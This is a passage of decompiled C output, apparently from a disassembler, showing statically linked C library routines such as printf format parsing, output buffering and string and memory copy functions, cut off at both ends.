  } while (iVar4 != 0);
LAB_004125e7:
  do {
    if (*pcVar3 == '\0') {
      *param_1 = param_2;
      uVar2 = 0;
LAB_004125f2:
      auVar5._8_8_ = uStack_18;
      auVar5._0_8_ = uVar2;
      return auVar5;
    }
    if ((*pcVar3 != '%') || (pcVar3 = pcVar3 + 1, *pcVar3 == '%')) {
      pcVar3 = pcVar3 + 1;
      goto LAB_004125e7;
    }
    *param_1 = pcVar3;
    iVar4 = FUN_00412836(param_1);
    if (iVar4 < 0) {
      uVar2 = 0xffffffff;
      goto LAB_004125f2;
    }
    pcVar3 = (char *)*param_1;
  } while( true );
}



undefined8 FUN_004125f8(long param_1,undefined4 *param_2)

{
  int iVar1;
  long lVar2;
  undefined4 *puVar3;
  undefined8 uStack_18;
  
  puVar3 = (undefined4 *)(param_1 + 0x50);
  for (lVar2 = 6; lVar2 != 0; lVar2 = lVar2 + -1) {
    *puVar3 = *param_2;
    param_2 = param_2 + 1;
    puVar3 = puVar3 + 1;
  }
  iVar1 = *(int *)(param_1 + 0x1c);
  if (0 < iVar1) {
    *(int *)(param_1 + 0x20) = iVar1;
    *(undefined4 *)(param_1 + 0x1c) = 0;
    *(undefined4 *)(param_1 + 8) = 0;
    *(undefined4 *)(param_1 + 0xc) = 0;
    FUN_0041263c(param_1);
    *(int *)(param_1 + 0x1c) = iVar1;
  }
  return uStack_18;
}



void FUN_0041263c(long param_1)

{
  uint uVar1;
  undefined4 uVar2;
  int iVar3;
  unkbyte10 *pVar4;
  undefined4 *puVar5;
  undefined8 *puVar6;
  unkbyte10 *pVar7;
  int iVar8;
  
  pVar7 = (unkbyte10 *)(param_1 + 0x70);
  if (*(int *)(param_1 + 0x1c) == 0) {
    if (*(int *)(param_1 + 0xc) == -0x80000000) {
      uVar1 = *(uint *)(param_1 + 0x50);
      if (uVar1 < 0x30) {
        puVar5 = (undefined4 *)((ulong)uVar1 + *(long *)(param_1 + 0x60));
        *(uint *)(param_1 + 0x50) = uVar1 + 8;
      }
      else {
        puVar5 = *(undefined4 **)(param_1 + 0x58);
        *(undefined4 **)(param_1 + 0x58) = puVar5 + 2;
      }
      uVar2 = *puVar5;
      *(undefined4 *)pVar7 = uVar2;
      *(undefined4 *)(param_1 + 0xc) = uVar2;
    }
    if (*(int *)(param_1 + 8) == -0x80000000) {
      uVar1 = *(uint *)(param_1 + 0x50);
      if (uVar1 < 0x30) {
        puVar5 = (undefined4 *)((ulong)uVar1 + *(long *)(param_1 + 0x60));
        *(uint *)(param_1 + 0x50) = uVar1 + 8;
      }
      else {
        puVar5 = *(undefined4 **)(param_1 + 0x58);
        *(undefined4 **)(param_1 + 0x58) = puVar5 + 2;
      }
      uVar2 = *puVar5;
      *(undefined4 *)pVar7 = uVar2;
      *(undefined4 *)(param_1 + 8) = uVar2;
    }
    for (iVar8 = 0; iVar8 < *(int *)(param_1 + 0x20); iVar8 = iVar8 + 1) {
      iVar3 = *(int *)(param_1 + 0x2c + (long)iVar8 * 4);
      if (iVar3 != 8) {
        if (8 < iVar3) {
          if (iVar3 != 0x400) {
            if (iVar3 < 0x401) {
              if ((iVar3 == 0x100) || (iVar3 == 0x200)) goto LAB_0041271c;
            }
            else if ((iVar3 != 0x800) && (iVar3 == 0x807)) {
              pVar4 = (unkbyte10 *)(*(long *)(param_1 + 0x58) + 0xfU & 0xfffffffffffffff0);
              *(unkbyte10 **)(param_1 + 0x58) = pVar4 + 1;
              *pVar7 = *pVar4;
              goto LAB_004127a6;
            }
          }
          goto LAB_0041277e;
        }
        if (iVar3 == 2) {
LAB_0041271c:
          uVar1 = *(uint *)(param_1 + 0x50);
          if (uVar1 < 0x30) {
            puVar5 = (undefined4 *)((ulong)uVar1 + *(long *)(param_1 + 0x60));
            *(uint *)(param_1 + 0x50) = uVar1 + 8;
          }
          else {
            puVar5 = *(undefined4 **)(param_1 + 0x58);
            *(undefined4 **)(param_1 + 0x58) = puVar5 + 2;
          }
          *(undefined4 *)pVar7 = *puVar5;
        }
        else {
          if (iVar3 < 3) {
            if (-1 < iVar3) goto LAB_0041271c;
LAB_0041277e:
            uVar1 = *(uint *)(param_1 + 0x50);
            if (uVar1 < 0x30) {
              puVar6 = (undefined8 *)((ulong)uVar1 + *(long *)(param_1 + 0x60));
              *(uint *)(param_1 + 0x50) = uVar1 + 8;
            }
            else {
LAB_00412794:
              puVar6 = *(undefined8 **)(param_1 + 0x58);
              *(undefined8 **)(param_1 + 0x58) = puVar6 + 1;
            }
          }
          else {
            if (iVar3 != 7) goto LAB_0041277e;
            uVar1 = *(uint *)(param_1 + 0x54);
            if (0xaf < uVar1) goto LAB_00412794;
            puVar6 = (undefined8 *)((ulong)uVar1 + *(long *)(param_1 + 0x60));
            *(uint *)(param_1 + 0x54) = uVar1 + 0x10;
          }
          *(undefined8 *)pVar7 = *puVar6;
        }
LAB_004127a6:
        pVar7 = pVar7 + 1;
      }
    }
  }
  else {
    if (*(int *)(param_1 + 0xc) == -0x80000000) {
      *(undefined4 *)(param_1 + 0xc) =
           *(undefined4 *)(pVar7 + ((ulong)*(byte *)(param_1 + 0x28) - 1));
    }
    if (*(int *)(param_1 + 8) == -0x80000000) {
      *(undefined4 *)(param_1 + 8) = *(undefined4 *)(pVar7 + ((ulong)*(byte *)(param_1 + 0x29) - 1))
      ;
    }
  }
  if (*(int *)(param_1 + 0xc) < 0) {
    *(uint *)(param_1 + 0x14) = *(uint *)(param_1 + 0x14) | 8;
    *(undefined4 *)(param_1 + 0x18) = 0x20;
    *(uint *)(param_1 + 0x14) = *(uint *)(param_1 + 0x14) & 0xfffffffe;
    *(int *)(param_1 + 0xc) = -*(int *)(param_1 + 0xc);
  }
  return;
}



undefined1 FUN_00412808(int param_1)

{
  short *psVar1;
  short *psVar2;
  
  psVar1 = (short *)&DAT_0041de18;
  do {
    psVar2 = psVar1;
    psVar1 = psVar2 + -1;
    if (*psVar1 == param_1) break;
  } while (&DAT_0041de00 < psVar1);
  return (&DAT_0041de18)[(int)((long)(psVar2 + -0x20ef01) >> 1)];
}



int FUN_00412836(long *param_1)

{
  long lVar1;
  char cVar2;
  int iVar3;
  int iVar4;
  long lVar5;
  uint uVar6;
  int iVar7;
  char *pcVar8;
  char *pcVar9;
  char *pcVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  char acStack_78 [32];
  uint local_58 [4];
  int local_48 [4];
  undefined1 local_38 [8];
  
  local_58[0] = 0;
  local_58[1] = 0;
  local_48[0] = 8;
  local_48[1] = 8;
  uVar14 = *(uint *)((long)param_1 + 0x1c);
  uVar13 = *(uint *)((long)param_1 + 0x14) & 0x80;
  if (uVar13 == 0) {
    pcVar9 = (char *)*param_1;
  }
  else {
    uVar11 = 0;
    do {
      lVar1 = *param_1;
      lVar5 = (long)(int)uVar11 * 4;
      cVar2 = (char)*(undefined4 *)(lVar1 + -4 + lVar5);
      acStack_78[(int)uVar11] = cVar2;
      if ((int)cVar2 != *(int *)(lVar1 + -4 + lVar5)) {
        return -1;
      }
    } while ((cVar2 != '\0') && (uVar11 = uVar11 + 1, uVar11 < 0x20));
    pcVar9 = acStack_78 + 1;
    acStack_78[0x1f] = 0;
  }
  iVar7 = 0;
  uVar11 = 0;
LAB_004128d4:
  pcVar10 = pcVar9;
  if (*pcVar9 == '*') {
    pcVar10 = pcVar9 + 1;
    local_48[-iVar7] = 0;
  }
  uVar6 = 0;
  while (cVar2 = *pcVar10, (PTR_DAT_00528d18[(long)cVar2 * 2] & 8) != 0) {
    if ((int)uVar6 < 0xfff) {
      uVar6 = uVar6 * 10 + -0x30 + (int)cVar2;
    }
    pcVar10 = pcVar10 + 1;
  }
  pcVar8 = pcVar9;
  if (pcVar9[-1] == '%') {
    if (0 < (int)uVar6 && cVar2 == '$') {
      pcVar9 = pcVar10 + 1;
      if (uVar14 == 0) {
        return -1;
      }
      local_58[2] = uVar6;
      if ((int)uVar14 < (int)uVar6) {
        uVar14 = uVar6;
      }
LAB_0041297e:
      do {
        pcVar8 = " +0-#\'I";
        uVar6 = 1;
        while (cVar2 = *pcVar8, pcVar8 = pcVar8 + 1, *pcVar9 != cVar2) {
          if (*pcVar8 == '\0') {
            uVar6 = 0;
            uVar13 = uVar13 & ~((int)(uVar13 & 10) >> 1);
            pcVar10 = pcVar9;
            if (pcVar9[-1] != '%') goto LAB_004128d4;
            goto LAB_004129c0;
          }
          uVar6 = uVar6 * 2;
        }
        pcVar9 = pcVar9 + 1;
        uVar13 = uVar13 | uVar6;
      } while( true );
    }
    if ((int)uVar14 < 1) {
      if ((pcVar10 <= pcVar9) || (uVar14 = 0, *pcVar9 == '0')) {
        uVar14 = 0;
        goto LAB_0041297e;
      }
    }
    else if (cVar2 != 'm') {
      return -1;
    }
  }
LAB_004129c0:
  if (*pcVar8 == '*') {
    if (uVar14 == 0) {
      if (pcVar8 + 1 != pcVar10) {
        return -1;
      }
    }
    else {
      if (*pcVar10 != '$') {
        return -1;
      }
      if ((int)uVar6 < 1) {
        return -1;
      }
      pcVar10 = pcVar10 + 1;
      local_58[-iVar7] = uVar6;
    }
    uVar6 = 0x80000000;
  }
  if (iVar7 != 0) goto LAB_00412a22;
  uVar11 = uVar6;
  if (*pcVar10 == '.') {
    pcVar9 = pcVar10 + 1;
    iVar7 = -1;
    goto LAB_004128d4;
  }
  uVar6 = 0xffffffff;
LAB_00412a22:
  pcVar9 = "hlLjztqZ";
  do {
    if (*pcVar10 == *pcVar9) {
      pcVar10 = pcVar10 + 1;
      break;
    }
    pcVar9 = pcVar9 + 1;
  } while (*pcVar9 != '\0');
  if ((pcVar9 == "lLjztqZ" || (long)(pcVar9 + -0x41dd90) < 1) && (*pcVar10 == *pcVar9)) {
    pcVar9 = pcVar9 + 9;
    pcVar10 = pcVar10 + 1;
  }
  uVar12 = (int)pcVar9[9] << 8;
  if (*pcVar10 == '\0') {
    return -1;
  }
  pcVar9 = "npxXoudifFeEgGaACScs";
  while (*pcVar10 != *pcVar9) {
    pcVar9 = pcVar9 + 1;
    if (*pcVar9 == '\0') goto LAB_00412ad0;
  }
  iVar7 = (int)pcVar9 + -0x41dde0;
  if ((0x11 < iVar7) && ((uVar12 & 0x400) != 0)) {
    iVar7 = (int)pcVar9 + -0x41dde2;
  }
  *(int *)((long)param_1 + 0x24) = iVar7;
  pcVar8 = "";
  do {
    pcVar8 = pcVar8 + 1;
  } while (*pcVar8 < iVar7);
  pcVar9 = "npxXoudifFeEgGaACScs";
  lVar5 = (long)((int)pcVar8 + -0x41ddd0);
  local_48[2] = ((int)*(short *)(&UNK_0041ddc0 + lVar5 * 2) | uVar12) &
                (int)*(short *)(&UNK_0041ddb0 + lVar5 * 2);
LAB_00412ad0:
  cVar2 = *pcVar10;
  *(uint *)(param_1 + 1) = uVar6;
  *(uint *)((long)param_1 + 0xc) = uVar11;
  *(undefined4 *)(param_1 + 4) = 1;
  *(int *)(param_1 + 2) = (int)cVar2;
  *(uint *)((long)param_1 + 0x14) = uVar13 & 0xfffffffb | uVar12 & 0xf00;
  *(uint *)(param_1 + 3) = (-(uint)((uVar13 & 4) == 0) & 0xfffffff0) + 0x30;
  if (*pcVar9 == '\0') {
    if (*pcVar10 != 'm') {
      return -1;
    }
    *(undefined4 *)((long)param_1 + 0x24) = 0x14;
    *(undefined4 *)(param_1 + 4) = 0;
  }
  if ((int)uVar14 < 1) {
    *(undefined1 *)((long)param_1 + 0x2a) = 1;
    FUN_00412e50((long)param_1 + 0x2c,local_48 + 2,(long)(int)param_1[4] << 2);
    goto LAB_00412bf0;
  }
  iVar7 = 0;
  do {
    if (iVar7 < 3) {
      uVar13 = local_58[iVar7];
      *(char *)((long)iVar7 + 0x28 + (long)param_1) = (char)uVar13;
      uVar13 = uVar13 & 0xff;
    }
    else {
      uVar13 = (iVar7 + local_58[2]) - 2;
    }
    if (((int)uVar14 < (int)uVar13) && (uVar14 = uVar13, 9 < (int)uVar13)) {
      return -1;
    }
    iVar4 = local_48[iVar7];
    iVar3 = *(int *)((long)param_1 + (long)(int)(uVar13 - 1) * 4 + 0x2c);
    if (iVar4 != 8) {
      if (iVar3 != 8 && iVar3 != iVar4) {
        iVar3 = FUN_00412808();
        iVar4 = FUN_00412808(iVar4);
        if (iVar4 < iVar3) goto LAB_00412bc1;
      }
      *(int *)((long)param_1 + (long)(int)(uVar13 - 1) * 4 + 0x2c) = local_48[iVar7];
    }
LAB_00412bc1:
    iVar7 = iVar7 + 1;
    if ((int)param_1[4] + 2 <= iVar7) {
LAB_00412bf0:
      *(uint *)((long)param_1 + 0x1c) = uVar14;
      if (*(char *)((long)param_1 + 0x14) < '\0') {
        *param_1 = *param_1 + ((long)pcVar10 - (long)local_38) * 4 + 0x100;
      }
      else {
        *param_1 = (long)(pcVar10 + 1);
      }
      return (int)param_1[4] + 2;
    }
  } while( true );
}



ulong FUN_00412c34(ulong param_1)

{
  undefined *puVar1;
  undefined1 *puVar2;
  undefined *puVar3;
  uint uVar4;
  undefined1 auStack_38 [32];
  
  puVar3 = PTR_DAT_00528928;
  if (*(int *)(PTR_DAT_00528928 + 0x50) == 0) {
    puVar1 = PTR_DAT_00528928 + 0x58;
    FUN_0040fede(auStack_38,FUN_0041082d,puVar1);
    FUN_00410a11(puVar1);
    puVar2 = *(undefined1 **)(puVar3 + 0x18);
    if (puVar2 < *(undefined1 **)(puVar3 + 0x30)) {
      *puVar2 = (char)(param_1 & 0xffffffff);
      param_1 = param_1 & 0xff;
      *(undefined1 **)(puVar3 + 0x18) = puVar2 + 1;
    }
    else {
      uVar4 = FUN_00412cd0(param_1 & 0xffffffff,puVar3);
      param_1 = (ulong)uVar4;
    }
    FUN_0040ff83(auStack_38,1);
  }
  else {
    puVar2 = *(undefined1 **)(PTR_DAT_00528928 + 0x18);
    if (puVar2 < *(undefined1 **)(PTR_DAT_00528928 + 0x30)) {
      *puVar2 = (char)param_1;
      param_1 = param_1 & 0xff;
      *(undefined1 **)(puVar3 + 0x18) = puVar2 + 1;
    }
    else {
      uVar4 = FUN_00412cd0(param_1,PTR_DAT_00528928);
      param_1 = (ulong)uVar4;
    }
  }
  return param_1;
}



ulong FUN_00412cd0(byte param_1,ushort *param_2)

{
  byte *pbVar1;
  int iVar2;
  long lVar3;
  byte local_11;
  
  pbVar1 = *(byte **)(param_2 + 0xc);
  if (pbVar1 < *(byte **)(param_2 + 0x18)) {
    *pbVar1 = param_1;
    *(byte **)(param_2 + 0xc) = pbVar1 + 1;
LAB_00412d80:
    return (ulong)param_1;
  }
  if (((*param_2 & 0xc0) == 0xc0) || (iVar2 = FUN_004161f0(param_2,0x80), iVar2 == 0)) {
    if (*(int *)(param_2 + 2) == -2) goto LAB_00412d80;
    if (*(long *)(param_2 + 8) == *(long *)(param_2 + 4)) {
      local_11 = param_1;
      lVar3 = FUN_00416058(param_2,&local_11,1);
      if (lVar3 != 0) goto LAB_00412d80;
    }
    else if ((*(long *)(param_2 + 8) != *(long *)(param_2 + 0xc)) ||
            (lVar3 = FUN_00411dd4(param_2), lVar3 == 0)) {
      pbVar1 = *(byte **)(param_2 + 0xc);
      *pbVar1 = param_1;
      *(byte **)(param_2 + 0xc) = pbVar1 + 1;
      if (((*param_2 & 0x100) == 0) ||
         ((param_1 != 10 || (lVar3 = FUN_00411dd4(param_2), lVar3 == 0)))) goto LAB_00412d80;
      *(long *)(param_2 + 0xc) = *(long *)(param_2 + 0xc) + -1;
    }
  }
  return 0xffffffff;
}



ulong FUN_00412d90(undefined8 param_1,undefined8 param_2)

{
  ulong uVar1;
  ulong uVar2;
  ulong uVar3;
  
  uVar1 = FUN_00413250();
  uVar2 = FUN_00412dc8(param_1,1,uVar1,param_2);
  uVar3 = 0xffffffff;
  if (uVar2 == uVar1) {
    uVar3 = uVar2 & 0xffffffff;
  }
  return uVar3;
}



undefined1  [16] FUN_00412dc8(undefined8 param_1,ulong param_2,ulong param_3,ushort *param_4)

{
  undefined1 auVar1 [16];
  int iVar2;
  ulong uVar3;
  undefined4 *puVar4;
  undefined1 auVar5 [16];
  undefined8 uStack_28;
  
  if ((*param_4 & 0xc0) == 0xc0) {
LAB_00412dfe:
    if (param_3 != 0 && param_2 != 0) {
      auVar1._8_8_ = 0;
      auVar1._0_8_ = param_2;
      if (param_3 <= SUB168((ZEXT816(0) << 0x40 | ZEXT816(0xffffffffffffffff)) / auVar1,0)) {
        uVar3 = FUN_004160ec(param_1,param_2 * param_3,param_4);
        uVar3 = uVar3 / param_2;
        goto LAB_00412e46;
      }
      *param_4 = *param_4 | 8;
      puVar4 = (undefined4 *)FUN_0040c803();
      *puVar4 = 0x16;
    }
  }
  else {
    iVar2 = FUN_004161f0(param_4,0x80);
    if (iVar2 == 0) goto LAB_00412dfe;
  }
  uVar3 = 0;
LAB_00412e46:
  auVar5._8_8_ = uStack_28;
  auVar5._0_8_ = uVar3;
  return auVar5;
}



undefined8 * FUN_00412e50(undefined8 *param_1,undefined8 *param_2,ulong param_3)

{
  undefined8 uVar1;
  undefined8 uVar2;
  undefined8 uVar3;
  ulong uVar4;
  undefined8 *puVar5;
  
  puVar5 = param_1;
  if (0x20 < param_3) {
    uVar4 = -(long)param_1 & 7;
    param_3 = param_3 - uVar4;
    for (; uVar4 != 0; uVar4 = uVar4 - 1) {
      *(undefined1 *)puVar5 = *(undefined1 *)param_2;
      param_2 = (undefined8 *)((long)param_2 + 1);
      puVar5 = (undefined8 *)((long)puVar5 + 1);
    }
    while (-1 < (long)(param_3 - 0x20)) {
      uVar1 = param_2[1];
      uVar2 = param_2[2];
      uVar3 = param_2[3];
      *puVar5 = *param_2;
      puVar5[1] = uVar1;
      puVar5[2] = uVar2;
      puVar5[3] = uVar3;
      param_2 = param_2 + 4;
      puVar5 = puVar5 + 4;
      param_3 = param_3 - 0x20;
    }
  }
  for (; param_3 != 0; param_3 = param_3 - 1) {
    *(undefined1 *)puVar5 = *(undefined1 *)param_2;
    param_2 = (undefined8 *)((long)param_2 + 1);
    puVar5 = (undefined8 *)((long)puVar5 + 1);
  }
  return param_1;
}



byte * FUN_00412ec0(byte *param_1,byte param_2,ulong param_3)

{
  ulong uVar1;
  byte *pbVar2;
  long lVar3;
  
  pbVar2 = param_1;
  if (7 < param_3) {
    lVar3 = (ulong)param_2 * 0x101010101010101;
    for (; ((ulong)pbVar2 & 7) != 0; pbVar2 = pbVar2 + 1) {
      *pbVar2 = param_2;
      param_3 = param_3 - 1;
    }
    uVar1 = param_3 >> 6;
    if (uVar1 != 0) {
      if (param_3 < 120000) {
        do {
          *(long *)pbVar2 = lVar3;
          *(long *)(pbVar2 + 8) = lVar3;
          *(long *)(pbVar2 + 0x10) = lVar3;
          *(long *)(pbVar2 + 0x18) = lVar3;
          *(long *)(pbVar2 + 0x20) = lVar3;
          *(long *)(pbVar2 + 0x28) = lVar3;
          *(long *)(pbVar2 + 0x30) = lVar3;
          *(long *)(pbVar2 + 0x38) = lVar3;
          pbVar2 = pbVar2 + 0x40;
          uVar1 = uVar1 - 1;
        } while (uVar1 != 0);
      }
      else {
        do {
          *(long *)pbVar2 = lVar3;
          *(long *)(pbVar2 + 8) = lVar3;
          *(long *)(pbVar2 + 0x10) = lVar3;
          *(long *)(pbVar2 + 0x18) = lVar3;
          *(long *)(pbVar2 + 0x20) = lVar3;
          *(long *)(pbVar2 + 0x28) = lVar3;
          *(long *)(pbVar2 + 0x30) = lVar3;
          *(long *)(pbVar2 + 0x38) = lVar3;
          pbVar2 = pbVar2 + 0x40;
          uVar1 = uVar1 - 1;
        } while (uVar1 != 0);
      }
    }
    for (uVar1 = (ulong)(((uint)param_3 & 0x3f) >> 3); uVar1 != 0; uVar1 = uVar1 - 1) {
      *(long *)pbVar2 = lVar3;
      pbVar2 = pbVar2 + 8;
    }
    param_3 = (ulong)((uint)param_3 & 7);
  }
  for (; param_3 != 0; param_3 = param_3 - 1) {
    *pbVar2 = param_2;
    pbVar2 = pbVar2 + 1;
  }
  return param_1;
}



ulong * FUN_00412fa0(ulong *param_1,ulong *param_2)

{
  char cVar3;
  ulong *puVar1;
  ulong uVar2;
  int iVar4;
  ulong *puVar5;
  
  puVar1 = param_1;
  if (((ulong)param_1 & 7) != 0) {
    iVar4 = 8 - ((uint)param_1 & 7);
    do {
      if ((char)*puVar1 == '\0') goto LAB_0041307d;
      puVar1 = (ulong *)((long)puVar1 + 1);
      iVar4 = iVar4 + -1;
    } while (iVar4 != 0);
  }
  while( true ) {
    uVar2 = *puVar1;
    puVar5 = puVar1 + 1;
    if ((uVar2 < 0x101010101010101) ||
       ((uVar2 + 0xfefefefefefefeff ^ uVar2 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    uVar2 = *puVar5;
    puVar5 = puVar1 + 2;
    if ((uVar2 < 0x101010101010101) ||
       ((uVar2 + 0xfefefefefefefeff ^ uVar2 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    uVar2 = *puVar5;
    puVar5 = puVar1 + 3;
    if ((uVar2 < 0x101010101010101) ||
       ((uVar2 + 0xfefefefefefefeff ^ uVar2 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    uVar2 = *puVar5;
    puVar5 = puVar1 + 4;
    if ((uVar2 < 0x101010101010101) ||
       (puVar1 = puVar5,
       (uVar2 + 0xfefefefefefefeff ^ uVar2 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
  }
  puVar1 = puVar5 + -1;
  if (((((char)uVar2 != '\0') && (puVar1 = (ulong *)((long)puVar5 + -7), (char)(uVar2 >> 8) != '\0')
       ) && (puVar1 = (ulong *)((long)puVar5 + -6), (uVar2 & 0xff0000) != 0)) &&
     (puVar1 = (ulong *)((long)puVar5 + -5), (uVar2 & 0xff000000) != 0)) {
    puVar1 = (ulong *)((long)puVar5 + -4);
    if ((((char)(uVar2 >> 0x20) != '\0') &&
        (puVar1 = (ulong *)((long)puVar5 + -3), (char)(uVar2 >> 0x28) != '\0')) &&
       (puVar1 = (ulong *)((long)puVar5 + -2), (uVar2 >> 0x20 & 0xff0000) != 0)) {
      puVar1 = (ulong *)((long)puVar5 + -1);
    }
  }
LAB_0041307d:
  if (((ulong)param_2 & 7) != 0) {
    iVar4 = 8 - ((uint)param_2 & 7);
    do {
      uVar2 = *param_2;
      *(char *)puVar1 = (char)uVar2;
      if ((char)uVar2 == '\0') {
        return param_1;
      }
      param_2 = (ulong *)((long)param_2 + 1);
      puVar1 = (ulong *)((long)puVar1 + 1);
      iVar4 = iVar4 + -1;
    } while (iVar4 != 0);
  }
  while( true ) {
    uVar2 = *param_2;
    puVar5 = puVar1;
    if ((uVar2 < 0x101010101010101) ||
       ((uVar2 + 0xfefefefefefefeff ^ uVar2 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    *puVar1 = uVar2;
    puVar5 = puVar1 + 1;
    uVar2 = param_2[1];
    if ((uVar2 < 0x101010101010101) ||
       ((uVar2 + 0xfefefefefefefeff ^ uVar2 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    *puVar5 = uVar2;
    puVar5 = puVar1 + 2;
    uVar2 = param_2[2];
    if ((uVar2 < 0x101010101010101) ||
       ((uVar2 + 0xfefefefefefefeff ^ uVar2 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    *puVar5 = uVar2;
    puVar5 = puVar1 + 3;
    uVar2 = param_2[3];
    param_2 = param_2 + 4;
    if ((uVar2 < 0x101010101010101) ||
       ((uVar2 + 0xfefefefefefefeff ^ uVar2 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    *puVar5 = uVar2;
    puVar1 = puVar1 + 4;
  }
  for (; (*(char *)puVar5 = (char)uVar2, (char)uVar2 != '\0' &&
         (cVar3 = (char)(uVar2 >> 8), *(char *)((long)puVar5 + 1) = cVar3, cVar3 != '\0'));
      uVar2 = uVar2 >> 0x10) {
    puVar5 = (ulong *)((long)puVar5 + 2);
  }
  return param_1;
}



undefined8 FUN_0041314c(byte *param_1,byte *param_2)

{
  byte bVar1;
  undefined8 uVar2;
  
  do {
    bVar1 = *param_1;
    if (bVar1 != *param_2) {
      uVar2 = 1;
      if (bVar1 < *param_2) {
        uVar2 = 0xffffffff;
      }
      return uVar2;
    }
    param_1 = param_1 + 1;
    param_2 = param_2 + 1;
  } while (bVar1 != 0);
  return 0;
}



ulong * FUN_00413170(ulong *param_1,ulong *param_2)

{
  char cVar2;
  ulong uVar1;
  int iVar3;
  ulong *puVar4;
  ulong *puVar5;
  
  puVar4 = param_1;
  if (((ulong)param_2 & 7) != 0) {
    iVar3 = 8 - ((uint)param_2 & 7);
    do {
      uVar1 = *param_2;
      *(char *)puVar4 = (char)uVar1;
      if ((char)uVar1 == '\0') {
        return param_1;
      }
      param_2 = (ulong *)((long)param_2 + 1);
      puVar4 = (ulong *)((long)puVar4 + 1);
      iVar3 = iVar3 + -1;
    } while (iVar3 != 0);
  }
  while( true ) {
    uVar1 = *param_2;
    puVar5 = puVar4;
    if ((uVar1 < 0x101010101010101) ||
       ((uVar1 + 0xfefefefefefefeff ^ uVar1 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    *puVar4 = uVar1;
    puVar5 = puVar4 + 1;
    uVar1 = param_2[1];
    if ((uVar1 < 0x101010101010101) ||
       ((uVar1 + 0xfefefefefefefeff ^ uVar1 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    *puVar5 = uVar1;
    puVar5 = puVar4 + 2;
    uVar1 = param_2[2];
    if ((uVar1 < 0x101010101010101) ||
       ((uVar1 + 0xfefefefefefefeff ^ uVar1 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    *puVar5 = uVar1;
    puVar5 = puVar4 + 3;
    uVar1 = param_2[3];
    param_2 = param_2 + 4;
    if ((uVar1 < 0x101010101010101) ||
       ((uVar1 + 0xfefefefefefefeff ^ uVar1 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    *puVar5 = uVar1;
    puVar4 = puVar4 + 4;
  }
  for (; (*(char *)puVar5 = (char)uVar1, (char)uVar1 != '\0' &&
         (cVar2 = (char)(uVar1 >> 8), *(char *)((long)puVar5 + 1) = cVar2, cVar2 != '\0'));
      uVar1 = uVar1 >> 0x10) {
    puVar5 = (ulong *)((long)puVar5 + 2);
  }
  return param_1;
}



long FUN_00413250(ulong *param_1)

{
  ulong *puVar1;
  ulong *puVar2;
  int iVar3;
  ulong uVar4;
  
  puVar1 = param_1;
  if (((ulong)param_1 & 7) != 0) {
    iVar3 = 8 - ((uint)param_1 & 7);
    do {
      if ((char)*puVar1 == '\0') goto LAB_0041332d;
      puVar1 = (ulong *)((long)puVar1 + 1);
      iVar3 = iVar3 + -1;
    } while (iVar3 != 0);
  }
  while( true ) {
    uVar4 = *puVar1;
    puVar2 = puVar1 + 1;
    if ((uVar4 < 0x101010101010101) ||
       ((uVar4 + 0xfefefefefefefeff ^ uVar4 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    uVar4 = *puVar2;
    puVar2 = puVar1 + 2;
    if ((uVar4 < 0x101010101010101) ||
       ((uVar4 + 0xfefefefefefefeff ^ uVar4 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    uVar4 = *puVar2;
    puVar2 = puVar1 + 3;
    if ((uVar4 < 0x101010101010101) ||
       ((uVar4 + 0xfefefefefefefeff ^ uVar4 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
    uVar4 = *puVar2;
    puVar2 = puVar1 + 4;
    if ((uVar4 < 0x101010101010101) ||
       (puVar1 = puVar2,
       (uVar4 + 0xfefefefefefefeff ^ uVar4 | 0xfefefefefefefeff) != 0xffffffffffffffff)) break;
  }
  puVar1 = puVar2 + -1;
  if (((((char)uVar4 != '\0') && (puVar1 = (ulong *)((long)puVar2 + -7), (char)(uVar4 >> 8) != '\0')
       ) && (puVar1 = (ulong *)((long)puVar2 + -6), (uVar4 & 0xff0000) != 0)) &&
     (puVar1 = (ulong *)((long)puVar2 + -5), (uVar4 & 0xff000000) != 0)) {
    puVar1 = (ulong *)((long)puVar2 + -4);
    if ((((char)(uVar4 >> 0x20) != '\0') &&
        (puVar1 = (ulong *)((long)puVar2 + -3), (char)(uVar4 >> 0x28) != '\0')) &&
       (puVar1 = (ulong *)((long)puVar2 + -2), (uVar4 >> 0x20 & 0xff0000) != 0)) {
      puVar1 = (ulong *)((long)puVar2 + -1);
    }
  }
LAB_0041332d:
  return (long)puVar1 - (long)param_1;
}



long FUN_00413334(long param_1,char *param_2,ulong param_3)

{
  char cVar1;
  char *pcVar2;
  char *pcVar3;
  ulong uVar4;
  
  pcVar3 = (char *)(param_1 + -1);
  if (3 < param_3) {
    uVar4 = param_3 >> 2;
    pcVar2 = pcVar3;
    do {
      cVar1 = *param_2;
      pcVar3 = pcVar2 + 1;
      *pcVar3 = cVar1;
      if (cVar1 == '\0') {
LAB_0041337f:
        uVar4 = param_3 - ((long)pcVar3 - param_1);
        goto LAB_004133ae;
      }
      cVar1 = param_2[1];
      pcVar3 = pcVar2 + 2;
      *pcVar3 = cVar1;
      if (cVar1 == '\0') goto LAB_0041337f;
      cVar1 = param_2[2];
      pcVar3 = pcVar2 + 3;
      *pcVar3 = cVar1;
      if (cVar1 == '\0') goto LAB_0041337f;
      cVar1 = param_2[3];
      pcVar3 = pcVar2 + 4;
      *pcVar3 = cVar1;
      if (cVar1 == '\0') goto LAB_0041337f;
      param_2 = param_2 + 4;
      uVar4 = uVar4 - 1;
      pcVar2 = pcVar3;
    } while (uVar4 != 0);
  }
  uVar4 = (ulong)((uint)param_3 & 3);
  if ((param_3 & 3) != 0) {
    do {
      cVar1 = *param_2;
      pcVar3 = pcVar3 + 1;
      param_2 = param_2 + 1;
      uVar4 = uVar4 - 1;
      *pcVar3 = cVar1;
